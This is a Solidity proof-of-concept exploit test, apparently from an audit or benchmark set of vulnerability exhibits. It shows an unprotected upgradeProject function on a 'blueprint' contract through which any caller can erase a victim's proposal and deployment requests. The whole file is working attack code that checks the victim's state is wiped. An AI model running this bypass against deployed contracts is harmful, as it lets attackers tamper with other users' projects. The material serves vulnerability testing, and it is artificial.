// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_284_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _attacker(attacker);

        // Project A: proposal request
        bytes32 pidA = keccak256("projectA");
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pidA, "recParam", "https://server");
        (, bytes32 reqPropBefore,) = blueprint.getProjectInfo(pidA);
        assertTrue(reqPropBefore != bytes32(0), "proposal request not set");

        // Access-control bypass: arbitrary caller resets proposal request
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("upgradeProject(bytes32)")), pidA
        );
        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqPropAfter,) = blueprint.getProjectInfo(pidA);
        assertEq(reqPropAfter, bytes32(0), "proposal request not reset");

        // Project B: deployment request, explicit attacker
        bytes32 pidB = keccak256("projectB");
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pidB, "base64Proposal", "https://server");
        (,, bytes32[] memory depBefore) = blueprint.getProjectInfo(pidB);
        assertEq(depBefore.length, 1, "deployment request not set");

        vm.prank(attacker);
        blueprint.upgradeProject(pidB);
        (,, bytes32[] memory depAfter) = blueprint.getProjectInfo(pidB);
        assertEq(depAfter.length, 0, "deployment request not reset");
    }
}
